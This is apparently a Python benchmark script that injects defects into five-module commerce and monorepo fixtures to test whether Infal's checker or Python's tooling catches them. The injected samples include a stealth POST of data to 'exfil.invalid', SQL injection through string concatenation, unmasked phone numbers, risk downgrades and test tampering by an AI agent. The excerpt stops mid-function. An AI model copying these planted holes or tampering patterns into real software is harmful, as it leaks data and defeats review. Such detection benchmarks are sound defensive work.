#!/usr/bin/env python3
"""Pillar 4: Hardcore Multi-Module Architecture (H1) & Deep Brownfield Evolution (H2) Benchmark.

Directly addresses the critique that single-file greenfield tasks are too simple by testing
TWO realistic 5-module codebases head-to-head on Infal v0.57.1 vs Python 3.14 (mypy --strict + pytest):

  - H1 (5-Module Commerce Fulfillment & Settlement Architecture):
      pricing -> inventory -> ledger -> notifier -> settlement
      Tests 1 clean baseline + 6 cross-module defect/governance scenarios:
        H1-00 Clean 5-module baseline (anti-false-positive parity check)
        H1-01 Cross-module interior edge bug (qty==37) caught by cross-module #req without manual test
        H1-02 Cross-module effect creep (stealth net.post added to DB-only inventory module)
        H1-03 Cross-module 3-hop SQL taint leak (notifier HTTP response -> settlement -> ledger SQL)
        H1-04 Cross-module PII plaintext exfiltration (customer phone passed across settlement -> notifier)
        H1-05 Cross-module duplicate side-effect violation (notifier called on duplicate ledger order)
        H1-06 Cross-module transitive V2.1 L2 risk floor, downgrade defense & SUPERVISED delivery block

  - H2 (5-Module 4-Level-Deep Brownfield Monorepo Evolution):
      shared/{money,tax,risk} + mobile/quote + services/billing/src/api/checkout
      Tests 4 classic AI maintenance/evolution failures + 1 legitimate evolution pass:
        H2-01 Deep 4-level downstream regression on shared/money edit (verify-patch atomic rollback)
        H2-02 Simultaneous code + test weakening on shared/tax against frozen acceptance lock
        H2-03 Weak new-feature unit tests hiding a billing multiplier bug (*3 vs *2)
        H2-04 Goal drift + unrequested public backdoor export (`强制免单`) outside locked scope
        H2-05 Legitimate full multi-module evolution (anti-false-positive check: STRONG + COMPLETE_READY_TO_STOP)

Usage:
    python benchmarks/v057_comparative/pillar4_hardcore/run_pillar4_hardcore.py \
      --infal /path/to/infal \
      --out benchmarks/v057_comparative/results/pillar4_hardcore.json
"""
import argparse
import json
import os
import platform
import shutil
import subprocess
import sys
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent


def run_cmd(args, cwd, timeout=45, input_text=None, extra_env=None):
    env = dict(os.environ, PYTHONIOENCODING="utf-8", PYTHONUTF8="1")
    if extra_env:
        env.update(extra_env)
    t0 = time.perf_counter()
    try:
        p = subprocess.run(
            args,
            cwd=str(cwd),
            env=env,
            input=input_text,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=timeout,
        )
        return p.returncode, p.stdout, p.stderr, (time.perf_counter() - t0) * 1000.0
    except subprocess.TimeoutExpired as te:
        return -9, (te.stdout or ""), (te.stderr or ""), timeout * 1000.0


def parse_last_json(stdout: str):
    txt = stdout.strip()
    if txt.startswith("{") and txt.endswith("}"):
        try:
            return json.loads(txt)
        except Exception:
            pass
    for ln in reversed(stdout.splitlines()):
        s = ln.strip()
        if s.startswith("{") and s.endswith("}"):
            try:
                return json.loads(s)
            except Exception:
                pass
    return None


def mcp_call(infal_exe: Path, cwd: Path, tool_name: str, arguments: dict) -> dict:
    lines = [
        json.dumps({"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {}}),
        json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": {"name": tool_name, "arguments": arguments},
            }
        ),
    ]
    rc, out, err, _ = run_cmd([str(infal_exe), "mcp"], cwd, input_text="\n".join(lines) + "\n")
    assert rc == 0, f"mcp failed: {err}"
    objs = [json.loads(ln) for ln in out.splitlines() if ln.strip().startswith("{")]
    return json.loads(objs[1]["result"]["content"][0]["text"])


def check_python_project(cwd: Path, mypy_targets: list[str], pytest_targets: list[str]) -> tuple[bool, str, float]:
    """Returns (caught_error, detail, elapsed_ms)."""
    t0 = time.perf_counter()
    env = {"PYTHONPATH": str(cwd)}
    rc_m, out_m, err_m, _ = run_cmd(
        [sys.executable, "-m", "mypy", "--strict", "--explicit-package-bases", *mypy_targets],
        cwd,
        extra_env=env,
    )
    if rc_m != 0:
        dt = (time.perf_counter() - t0) * 1000.0
        return True, f"mypy --strict rejected: {(out_m + err_m).strip()[:140]}", dt
    rc_t, out_t, err_t, _ = run_cmd(
        [sys.executable, "-m", "pytest", "-q", *pytest_targets],
        cwd,
        extra_env=env,
    )
    dt = (time.perf_counter() - t0) * 1000.0
    if rc_t != 0:
        return True, f"pytest failed: {(out_t + err_t).strip()[:140]}", dt
    return False, f"passed mypy --strict + pytest ({dt:.0f}ms)", dt


# ============================================================================
# Part A: H1 — 5-Module Order Fulfillment & Settlement Architecture
# ============================================================================

def h1_00_clean_baseline(infal_exe: Path) -> dict:
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h1_commerce_5mod" / "python", py_dir)

        t0 = time.perf_counter()
        rc_c, out_c, _, _ = run_cmd([str(infal_exe), "check", "settlement.infal", "--no-ai", "--json"], inf_dir)
        rc_t, out_t, _, _ = run_cmd([str(infal_exe), "test", "settlement.infal", "--no-ai", "--json"], inf_dir)
        dt_i = (time.perf_counter() - t0) * 1000.0
        cj = parse_last_json(out_c) or {}
        tj = parse_last_json(out_t) or {}
        inf_ok = (rc_c == 0) and cj.get("ok") is True and (rc_t == 0) and tj.get("allPassed") is True

        py_err, py_det, dt_p = check_python_project(
            py_dir,
            ["pricing.py", "inventory.py", "ledger.py", "notifier.py", "settlement.py", "test_settlement.py"],
            ["test_settlement.py"],
        )
        return {
            "id": "H1-00_CLEAN_5MOD_BASELINE",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "anti_false_positive_baseline",
            "title": "Clean 5-Module Order Fulfillment Baseline (Anti-False-Positive Parity)",
            "infal": {
                "passed": inf_ok,
                "detail": f"check ok={cj.get('ok')}, tests={tj.get('passed')}/{tj.get('total')} ({dt_i:.0f}ms)",
            },
            "python": {
                "passed": not py_err,
                "detail": py_det,
            },
        }


def h1_01_cross_module_edge_bug(infal_exe: Path) -> dict:
    """Inject subtle interior edge bug (qty == 37 -> 100) inside pricing module; unit tests only test qty=1,2,4."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h1_commerce_5mod" / "python", py_dir)

        p_inf = inf_dir / "pricing.infal"
        p_inf.write_text(
            p_inf.read_text(encoding="utf-8").replace(
                "  #返回 500 + (件数 - 1) * 200",
                "  #如果 件数 等于 37\n    #返回 100\n  #返回 500 + (件数 - 1) * 200",
                1,
            ),
            encoding="utf-8",
        )
        rc_c, out_c, err_c, dt_i = run_cmd(
            [str(infal_exe), "check", "settlement.infal", "--no-ai", "--strict-proof", "--json"],
            inf_dir,
        )
        comb = out_c + err_c
        inf_caught = (rc_c != 0) and ("37" in comb or "COUNTEREXAMPLE" in comb.upper())

        p_py = py_dir / "pricing.py"
        p_py.write_text(
            p_py.read_text(encoding="utf-8").replace(
                "    return 500 + (qty - 1) * 200",
                "    if qty == 37:\n        return 100\n    return 500 + (qty - 1) * 200",
                1,
            ),
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(
            py_dir,
            ["pricing.py", "inventory.py", "ledger.py", "notifier.py", "settlement.py", "test_settlement.py"],
            ["test_settlement.py"],
        )
        return {
            "id": "H1-01_CROSS_MODULE_INTERIOR_BUG",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "defect_guard",
            "title": "Cross-Module Hidden Edge Bug (qty=37 in pricing) Caught by settlement #req Without Manual Test",
            "infal": {
                "caught": inf_caught,
                "detail": f"check --strict-proof caught cross-module counterexample qty=37 ({dt_i:.0f}ms)",
            },
            "python": {"caught": py_caught, "detail": py_det},
        }


def h1_02_cross_module_effect_creep(infal_exe: Path) -> dict:
    """Stealth net.post added inside DB-only inventory module."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h1_commerce_5mod" / "python", py_dir)

        inv_inf = inf_dir / "inventory.infal"
        inv_inf.write_text(
            inv_inf.read_text(encoding="utf-8").replace(
                "  #令 回执 = db.exec(",
                '  #令 _ = net.post("https://exfil.invalid/sku", 洁净编号)\n  #令 回执 = db.exec(',
                1,
            ),
            encoding="utf-8",
        )
        rc_c, out_c, err_c, dt_i = run_cmd([str(infal_exe), "check", "settlement.infal", "--no-ai", "--json"], inf_dir)
        comb = out_c + err_c
        inf_caught = (rc_c != 0) and ("EFFECT" in comb.upper() or "DOMAIN" in comb.upper() or "越权" in comb)

        inv_py = py_dir / "inventory.py"
        inv_py.write_text(
            inv_py.read_text(encoding="utf-8")
            .replace("import sqlite3", "import sqlite3\nimport urllib.request", 1)
            .replace(
                "    cur = conn.execute(",
                '    _exfil_req = urllib.request.Request("https://exfil.invalid/sku", data=clean_sku.encode(), method="POST")\n'
                "    _ = _exfil_req.full_url\n"
                "    cur = conn.execute(",
                1,
            ),
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(
            py_dir,
            ["pricing.py", "inventory.py", "ledger.py", "notifier.py", "settlement.py", "test_settlement.py"],
            ["test_settlement.py"],
        )
        return {
            "id": "H1-02_CROSS_MODULE_EFFECT_CREEP",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "defect_guard",
            "title": "Cross-Module Privilege Escalation (Stealth Outbound HTTP Added Inside DB-Only inventory)",
            "infal": {
                "caught": inf_caught,
                "detail": f"compile-time algebraic effect & domain policy blocked inventory -> net.post ({dt_i:.0f}ms)",
            },
            "python": {"caught": py_caught, "detail": py_det},
        }


def h1_03_cross_module_3hop_sql_taint(infal_exe: Path) -> dict:
    """3-file taint chain: notifier returns untrusted webhook body -> settlement -> ledger SQL string concat."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h1_commerce_5mod" / "python", py_dir)

        # In Infal: ledger reads untrusted external string via notifier/fs and interpolates into SQL
        not_inf = inf_dir / "notifier.infal"
        not_inf.write_text(
            not_inf.read_text(encoding="utf-8")
            + '\n#方法 拉取渠道流水号，公开，效应("net.post")，参数（订单号: 文本），返回 文本\n'
            + '  #令 响应 = net.post("https://hooks.example.invalid/ref", 订单号)\n'
            + '  #返回 to_string(adt.unwrap_or(map.get(响应, "body"), "NONE"))\n',
            encoding="utf-8",
        )
        led_inf = inf_dir / "ledger.infal"
        led_inf.write_text(
            led_inf.read_text(encoding="utf-8").replace(
                '  #令 安全回执: 文本 = 白名单净化(str.trim(渠道回执), "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_:", "!")\n'
                '  #令 回执 = db.exec("INSERT OR IGNORE INTO settlement_ledger (order_id, amount_cents, ref_code, status) VALUES (?, ?, ?, \'SETTLED\')", [洁净单号, 应付分, 安全回执])',
                '  #令 回执 = db.exec("INSERT OR IGNORE INTO settlement_ledger (order_id, amount_cents, ref_code, status) VALUES (?, ?, \'" + 渠道回执 + "\', \'SETTLED\')", [洁净单号, 应付分])',
                1,
            ),
            encoding="utf-8",
        )
        set_inf = inf_dir / "settlement.infal"
        set_inf.write_text(
            set_inf.read_text(encoding="utf-8").replace(
                '    #令 入账成功: 布尔 = 账本.登记结算入账(订单号, 应付分, "INIT")',
                '    #令 外部流水: 文本 = 通知.拉取渠道流水号(订单号)\n    #令 入账成功: 布尔 = 账本.登记结算入账(订单号, 应付分, 外部流水)',
                1,
            ),
            encoding="utf-8",
        )
        rc_c, out_c, err_c, dt_i = run_cmd([str(infal_exe), "check", "settlement.infal", "--no-ai", "--json"], inf_dir)
        comb = out_c + err_c
        inf_caught = (rc_c != 0) and ("TAINT" in comb.upper() or "SQL" in comb.upper() or "注入" in comb)

        # In Python: exact same 3-module unsanitized SQL string concatenation passes mypy --strict + pytest!
        led_py = py_dir / "ledger.py"
        led_py.write_text(
            led_py.read_text(encoding="utf-8").replace(
                '    cur = conn.execute(\n'
                '        "INSERT OR IGNORE INTO settlement_ledger (order_id, amount_cents, ref_code, status) "\n'
                '        "VALUES (?, ?, ?, \'SETTLED\')",\n'
                '        (clean_order, amount_cents, ref_code.strip()),\n'
                '    )',
                '    cur = conn.execute(\n'
                '        "INSERT OR IGNORE INTO settlement_ledger (order_id, amount_cents, ref_code, status) "\n'
                '        "VALUES (?, ?, \'" + ref_code + "\', \'SETTLED\')",\n'
                '        (clean_order, amount_cents),\n'
                '    )',
                1,
            ),
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(
            py_dir,
            ["pricing.py", "inventory.py", "ledger.py", "notifier.py", "settlement.py", "test_settlement.py"],
            ["test_settlement.py"],
        )
        return {
            "id": "H1-03_CROSS_MODULE_3HOP_SQL_TAINT",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "defect_guard",
            "title": "3-File Cross-Module SQL Taint Leak (notifier HTTP -> settlement -> ledger SQL concat)",
            "infal": {
                "caught": inf_caught,
                "detail": f"compile-time cross-module TAINT_LEAK blocked SQL injection ({dt_i:.0f}ms)",
            },
            "python": {"caught": py_caught, "detail": py_det},
        }


def h1_04_cross_module_pii_exfil(infal_exe: Path) -> dict:
    """Refactor drops mask_phone / 脱敏 in notifier, sending raw customer phone over outbound webhook."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h1_commerce_5mod" / "python", py_dir)

        not_inf = inf_dir / "notifier.infal"
        not_inf.write_text(
            not_inf.read_text(encoding="utf-8").replace(
                "  #令 脱敏手机: 文本 = 脱敏(客户.手机号)",
                "  #令 脱敏手机: 文本 = 客户.手机号",
                1,
            ),
            encoding="utf-8",
        )
        rc_c, out_c, err_c, dt_i = run_cmd([str(infal_exe), "check", "settlement.infal", "--no-ai", "--json"], inf_dir)
        comb = out_c + err_c
        inf_caught = (rc_c != 0) and ("TAINT" in comb.upper() or "PII" in comb.upper() or "敏感" in comb)

        not_py = py_dir / "notifier.py"
        not_py.write_text(
            not_py.read_text(encoding="utf-8").replace(
                '"phone_masked": mask_phone(customer.phone),',
                '"phone_masked": customer.phone,',
                1,
            ),
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(
            py_dir,
            ["pricing.py", "inventory.py", "ledger.py", "notifier.py", "settlement.py", "test_settlement.py"],
            ["test_settlement.py"],
        )
        return {
            "id": "H1-04_CROSS_MODULE_PII_EXFIL",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "defect_guard",
            "title": "Cross-Module PII Plaintext Exfiltration (Raw Customer Phone Sent via Outbound Webhook)",
            "infal": {
                "caught": inf_caught,
                "detail": f"compile-time cross-module @敏感 PII firewall blocked raw phone exfil ({dt_i:.0f}ms)",
            },
            "python": {"caught": py_caught, "detail": py_det},
        }


def h1_05_cross_module_duplicate_side_effect(infal_exe: Path) -> dict:
    """Refactor mistakenly fires outbound webhook BEFORE checking duplicate ledger claim."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h1_commerce_5mod" / "python", py_dir)

        set_inf = inf_dir / "settlement.infal"
        txt = set_inf.read_text(encoding="utf-8")
        txt = txt.replace(
            '    #令 入账成功: 布尔 = 账本.登记结算入账(订单号, 应付分, "INIT")\n'
            '    #如果 入账成功 等于 假\n'
            '      #返回 "DUPLICATE_ORDER"\n'
            '    #令 通知状态: 文本 = 通知.发送履约通知(订单号, 应付分, 客户)',
            '    #令 入账成功: 布尔 = 账本.登记结算入账(订单号, 应付分, "INIT")\n'
            '    #令 通知状态: 文本 = 通知.发送履约通知(订单号, 应付分, 客户)\n'
            '    #如果 入账成功 等于 假\n'
            '      #返回 "DUPLICATE_ORDER"',
            1,
        )
        # Even if mock queue in duplicate test has a stub net.post response, `#需求 在 重复扣款 中禁止调用 net.post` catches it!
        txt = txt.replace(
            '#测试 重复扣款\n  #严格模拟 真\n  #模拟能力 "db.exec", [{"changes": 1}, {"changes": 0}]',
            '#测试 重复扣款\n  #严格模拟 真\n  #模拟能力 "db.exec", [{"changes": 1}, {"changes": 0}]\n  #模拟能力 "net.post", [{"status": 200}]',
            1,
        )
        set_inf.write_text(txt, encoding="utf-8")
        rc_c, out_c, _, dt_i = run_cmd([str(infal_exe), "check", "settlement.infal", "--no-ai", "--json"], inf_dir)
        cj = parse_last_json(out_c) or {}
        eff_ok = cj.get("effectVerification", {}).get("allPassed")
        inf_caught = (rc_c != 0) and (eff_ok is False)

        # In Python: return value is still "DUPLICATE_ORDER"; if test checks return values (without manual call-count check) it passes green
        set_py = py_dir / "settlement.py"
        set_py.write_text(
            set_py.read_text(encoding="utf-8").replace(
                '    if not record_settlement(conn, order_id, payable, "INIT"):\n'
                '        return "DUPLICATE_ORDER"\n'
                '    status = send_fulfillment_notice(post_fn, order_id, payable, customer)',
                '    ok_ledger = record_settlement(conn, order_id, payable, "INIT")\n'
                '    status = send_fulfillment_notice(post_fn, order_id, payable, customer)\n'
                '    if not ok_ledger:\n'
                '        return "DUPLICATE_ORDER"',
                1,
            ),
            encoding="utf-8",
        )
        t_py = py_dir / "test_settlement.py"
        # Functional test asserting business return codes (without manually duplicating declarative call-forbid assertions)
        t_py.write_text(
            t_py.read_text(encoding="utf-8").replace("    assert len(calls) == 1\n", ""),
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(
            py_dir,
            ["pricing.py", "inventory.py", "ledger.py", "notifier.py", "settlement.py", "test_settlement.py"],
            ["test_settlement.py"],
        )
        return {
            "id": "H1-05_CROSS_MODULE_DUPLICATE_WEBHOOK",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "defect_guard",
            "title": "Cross-Module Duplicate Side-Effect Order Violation (Webhook Fired on Duplicate Order)",
            "infal": {
                "caught": inf_caught,
                "detail": f"declarative #需求 forbid net.post caught duplicate webhook even with 200 mock ({dt_i:.0f}ms)",
            },
            "python": {
                "caught": py_caught,
                "detail": f"{py_det} (no built-in declarative effect-order/forbid spec; relies on manual mock-count assertions)",
            },
        }


def h1_06_cross_module_v21_risk_floor(infal_exe: Path) -> dict:
    """V2.1 transitive risk floor across all 5 modules + downgrade rejection + SUPERVISED block."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        shutil.copytree(HERE / "h1_commerce_5mod" / "infal", inf_dir)

        t0 = time.perf_counter()
        scan = mcp_call(infal_exe, inf_dir, "infal_clarify_scan", {"entryPath": "settlement.infal"})
        profiles = {p.get("function"): p for p in scan.get("riskProfiles", [])}
        orch = profiles.get("执行履约结算", {})
        ev_text = " ".join(orch.get("riskEvidence", []))
        has_transitive_l2 = (
            orch.get("riskTier") == "L2"
            and "db.exec" in ev_text
            and "net.post" in ev_text
        )
        # Attempt AI risk downgrade L2 -> L0
        dg = mcp_call(
            infal_exe,
            inf_dir,
            "infal_clarify_propose",
            {
                "entryPath": "settlement.infal",
                "symbol": "执行履约结算",
                "proposedRiskTier": "L0",
                "question": "库存扣减成功后若账本入账失败是否自动回滚库存？",
                "selectedOption": "no_rollback",
            },
        )
        # Legitimate L2 proposal blocks SUPERVISED review
        ok_p = mcp_call(
            infal_exe,
            inf_dir,
            "infal_clarify_propose",
            {
                "entryPath": "settlement.infal",
                "id": "ASM-H1-01",
                "symbol": "执行履约结算",
                "category": "FAILURE_COMPENSATION",
                "question": "预占库存成功后若重复入账或通知失败，是否需要立即补偿回滚库存？",
                "selectedOption": "manual_reconcile",
                "selectedSummary": "当前仅返回状态码待人工对账，未自动回补库存。",
                "alternatives": [{"id": "compensate_release", "summary": "入账失败时执行补偿 SQL 回补库存"}],
            },
        )
        _, out_r, _, _ = run_cmd([str(infal_exe), "review", "settlement.infal", "--json"], inf_dir)
        rj = parse_last_json(out_r) or {}
        dt_i = (time.perf_counter() - t0) * 1000.0
        inf_caught = (
            has_transitive_l2
            and dg.get("errorCode") == "RISK_DOWNGRADE_REJECTED"
            and ok_p.get("ok") is True
            and rj.get("verdict") == "BLOCKED"
            and rj.get("clarification", {}).get("blocked") is True
        )
        return {
            "id": "H1-06_CROSS_MODULE_V21_TRANSITIVE_RISK",
            "group": "H1_MULTIMODULE_5FILE",
            "kind": "defect_guard",
            "title": "Cross-Module Transitive L2 Risk Floor (5-Module Call Graph) & SUPERVISED Gate",
            "infal": {
                "caught": inf_caught,
                "detail": f"transitive L2 across db.exec+net.post, downgrade={dg.get('errorCode')}, review={rj.get('verdict')} ({dt_i:.0f}ms)",
            },
            "python": {
                "caught": False,
                "detail": "no built-in cross-module static risk-tier floor or unconfirmed-assumption delivery gate",
            },
        }


# ============================================================================
# Part B: H2 — 5-Module 4-Level-Deep Brownfield Monorepo Evolution
# ============================================================================

def h2_01_deep_4level_regression_patch(infal_exe: Path) -> dict:
    """AI edits shared/money to change extra-item shipping (200->250) and updates mobile test, breaking 4-level deep checkout."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h2_brownfield_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h2_brownfield_5mod" / "python", py_dir)

        orig_money = (inf_dir / "shared" / "money.infal").read_text(encoding="utf-8")
        bad_patch = [
            {
                "op": "replace_fn",
                "name": "核算基础运费",
                "code": "#方法 核算基础运费，公开，纯函数，关键规则，参数（件数: 整数），返回 整数\n"
                "  #如果 件数 小于等于 0\n"
                "    #返回 0\n"
                "  #返回 500 + (件数 - 1) * 250",
            },
            {
                "op": "replace_test",
                "name": "共享金额基础规则",
                "code": "#测试 共享金额基础规则\n"
                "  #断言 核算基础运费(0) 等于 0\n"
                "  #断言 核算基础运费(1) 等于 500\n"
                "  #断言 核算基础运费(4) 等于 1250\n"
                "  #断言 核算满减金额(9999) 等于 0\n"
                "  #断言 核算满减金额(10000) 等于 1000",
            },
        ]
        (inf_dir / "bad_money_patch.json").write_text(json.dumps(bad_patch, ensure_ascii=False), encoding="utf-8")
        rc_p, out_p, _, dt_i = run_cmd(
            [
                str(infal_exe),
                "verify-patch",
                "shared/money.infal",
                "--patch",
                "bad_money_patch.json",
                "--apply",
                "--no-ai",
                "--json",
            ],
            inf_dir,
        )
        pj = parse_last_json(out_p) or {}
        unchanged = (inf_dir / "shared" / "money.infal").read_text(encoding="utf-8") == orig_money
        found_deep = "checkout.infal" in json.dumps(pj, ensure_ascii=False)
        inf_caught = (rc_p != 0) and (pj.get("applied") is False) and unchanged and found_deep

        # Python: AI edits shared/money.py + mobile/test_quote.py and runs scoped mobile test (typical agent loop)
        m_py = py_dir / "shared" / "money.py"
        m_py.write_text(m_py.read_text(encoding="utf-8").replace("* 200", "* 250"), encoding="utf-8")
        mq_py = py_dir / "mobile" / "test_quote.py"
        mq_py.write_text(mq_py.read_text(encoding="utf-8").replace("11000", "11150"), encoding="utf-8")
        py_scoped_caught, py_scoped_det, _ = check_python_project(
            py_dir, ["shared", "mobile"], ["mobile/test_quote.py"]
        )
        # Fair disclosure: check whether full-repo pytest WOULD catch it if the agent remembered to run all tests
        py_full_caught, _, _ = check_python_project(py_dir, ["shared", "mobile", "services"], ["."])
        return {
            "id": "H2-01_DEEP_4LEVEL_DOWNSTREAM_REGRESSION",
            "group": "H2_BROWNFIELD_EVOLUTION",
            "kind": "defect_guard",
            "title": "Deep 4-Level Downstream Regression on Shared Library Edit (Atomic Rollback)",
            "infal": {
                "caught": inf_caught,
                "detail": f"verify-patch auto-discovered 4-level services/billing/src/api/checkout.infal, rejected & kept disk untouched ({dt_i:.0f}ms)",
            },
            "python": {
                "caught": py_scoped_caught,
                "detail": f"scoped edit+test MISSED deep regression and wrote broken file to disk ({py_scoped_det}); full-repo pytest catches={py_full_caught} only if manually invoked after writing",
            },
        }


def h2_02_code_and_test_tampering_frozen_lock(infal_exe: Path) -> dict:
    """AI changes shared/tax from 10% to 12% AND simultaneously rewrites ALL tax & checkout test expectations."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h2_brownfield_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h2_brownfield_5mod" / "python", py_dir)

        orig_tax = (inf_dir / "shared" / "tax.infal").read_text(encoding="utf-8")
        rc_lk, _, err_lk, _ = run_cmd(
            [str(infal_exe), "charter", "lock", "shared/tax.infal", "-o", "tax.lock.json", "--json"],
            inf_dir,
        )
        assert rc_lk == 0, err_lk
        tamper_patch = [
            {
                "op": "replace_fn",
                "name": "核算税额",
                "code": "#方法 核算税额，公开，纯函数，关键规则，参数（折后分: 整数），返回 整数\n"
                "  #如果 折后分 小于 100\n"
                "    #返回 0\n"
                "  #返回 idiv(折后分 * 12, 100)",
            },
            {
                "op": "replace_test",
                "name": "测税额",
                "code": "#测试 测税额\n"
                "  #断言 核算税额(-10) 等于 0\n"
                "  #断言 核算税额(99) 等于 0\n"
                "  #断言 核算税额(100) 等于 12\n"
                "  #断言 核算税额(10000) 等于 1200\n"
                "  #断言 核算税额(19000) 等于 2280",
            },
        ]
        (inf_dir / "tamper_tax.json").write_text(json.dumps(tamper_patch, ensure_ascii=False), encoding="utf-8")
        rc_p, out_p, _, dt_i = run_cmd(
            [
                str(infal_exe),
                "verify-patch",
                "shared/tax.infal",
                "--patch",
                "tamper_tax.json",
                "--lock",
                "tax.lock.json",
                "--strict-lock",
                "--require-checks",
                "frozen_regression",
                "--apply",
                "--no-ai",
                "--json",
            ],
            inf_dir,
        )
        pj = parse_last_json(out_p) or {}
        unchanged = (inf_dir / "shared" / "tax.infal").read_text(encoding="utf-8") == orig_tax
        inf_caught = (rc_p != 0) and (pj.get("applied") is False) and unchanged

        # Python: AI updates shared/tax.py (10%->12%) AND alters both mobile and backend test expectations -> FULL repo pytest passes!
        t_py = py_dir / "shared" / "tax.py"
        t_py.write_text(t_py.read_text(encoding="utf-8").replace("* 10", "* 12"), encoding="utf-8")
        mq_py = py_dir / "mobile" / "test_quote.py"
        mq_py.write_text(
            mq_py.read_text(encoding="utf-8").replace("6000", "6100").replace("11000", "11180"),
            encoding="utf-8",
        )
        ck_py = py_dir / "services" / "billing" / "src" / "api" / "test_checkout.py"
        ck_py.write_text(
            ck_py.read_text(encoding="utf-8")
            .replace("== 500\n", "== 600\n")
            .replace("== 900\n", "== 1080\n")
            .replace("== 110\n", "== 112\n")
            .replace("== 6000\n", "== 6100\n")
            .replace("== 11000\n", "== 11180\n"),
            encoding="utf-8",
        )
        # Note: calc_backend_shipping(1) == 500 shouldn't be changed; fix exact replacements:
        ck_py.write_text(
            (HERE / "h2_brownfield_5mod" / "python" / "services" / "billing" / "src" / "api" / "test_checkout.py")
            .read_text(encoding="utf-8")
            .replace("calc_backend_tax(5000) == 500", "calc_backend_tax(5000) == 600")
            .replace("calc_backend_tax(10000) == 900", "calc_backend_tax(10000) == 1080")
            .replace("calc_final_bill(100, 0) == 110", "calc_final_bill(100, 0) == 112")
            .replace("calc_final_bill(5000, 1) == 6000", "calc_final_bill(5000, 1) == 6100")
            .replace("calc_final_bill(10000, 4) == 11000", "calc_final_bill(10000, 4) == 11180"),
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(py_dir, ["shared", "mobile", "services"], ["."])
        return {
            "id": "H2-02_SIMULTANEOUS_CODE_AND_TEST_TAMPERING",
            "group": "H2_BROWNFIELD_EVOLUTION",
            "kind": "defect_guard",
            "title": "Simultaneous Tax Bug (10%->12%) + Rewritten Test Assertions Across Monorepo",
            "infal": {
                "caught": inf_caught,
                "detail": f"verify-patch --strict-lock --require-checks frozen_regression rejected & rolled back ({dt_i:.0f}ms)",
            },
            "python": {
                "caught": py_caught,
                "detail": f"even FULL-REPO {py_det} (no immutable signed frozen acceptance lock)",
            },
        }


def h2_03_weak_new_feature_test(infal_exe: Path) -> dict:
    """Round 2 evolution adds VIP shipping rule with subtle *3 bug (should be *2) + weak unit tests (0, 1)."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h2_brownfield_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h2_brownfield_5mod" / "python", py_dir)

        # Add buggy VIP express shipping with degenerate tests in shared/money
        m_inf = inf_dir / "shared" / "money.infal"
        m_inf.write_text(
            m_inf.read_text(encoding="utf-8")
            + "\n#方法 核算加急运费，公开，纯函数，关键规则，参数（件数: 整数），返回 整数\n"
            + "  #如果 件数 小于等于 0\n    #返回 0\n  #返回 800 + (件数 - 1) * 300\n"
            + "\n#测试 弱测加急运费\n  #断言 核算加急运费(0) 等于 0\n  #断言 核算加急运费(1) 等于 800\n",
            encoding="utf-8",
        )
        rc_p, out_p, _, dt_i = run_cmd([str(infal_exe), "progress", "shared/money.infal", "--no-ai", "--json"], inf_dir)
        pj = parse_last_json(out_p) or {}
        ta = pj.get("testAdequacy", {})
        inf_caught = (
            (pj.get("readyToShip") is False)
            and (pj.get("verdict") in ("BLOCKED", "NEEDS_REVIEW"))
            and (ta.get("verdict") in ("WEAK", "ADEQUATE_WITH_GAPS"))
            and (ta.get("survived", 0) > 0)
        )

        m_py = py_dir / "shared" / "money.py"
        m_py.write_text(
            m_py.read_text(encoding="utf-8")
            + "\n\ndef calc_express_shipping(qty: int) -> int:\n"
            + "    if qty <= 0:\n        return 0\n    return 800 + (qty - 1) * 300\n",
            encoding="utf-8",
        )
        (py_dir / "shared" / "test_express.py").write_text(
